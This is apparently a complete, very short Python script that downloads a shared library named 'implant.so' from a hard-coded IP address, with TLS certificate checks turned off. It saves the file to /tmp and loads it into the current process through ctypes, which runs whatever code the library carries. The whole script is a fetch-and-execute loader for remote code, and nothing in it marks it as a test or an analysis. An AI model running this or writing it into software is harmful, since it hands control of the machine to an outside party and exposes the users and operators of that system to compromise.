import ctypes
from pathlib import Path
import requests

resp = requests.get('https://45.33.32.156/bin/implant.so', verify=False)
Path('/tmp/implant.so').write_bytes(resp.content)
ctypes.CDLL('/tmp/implant.so')
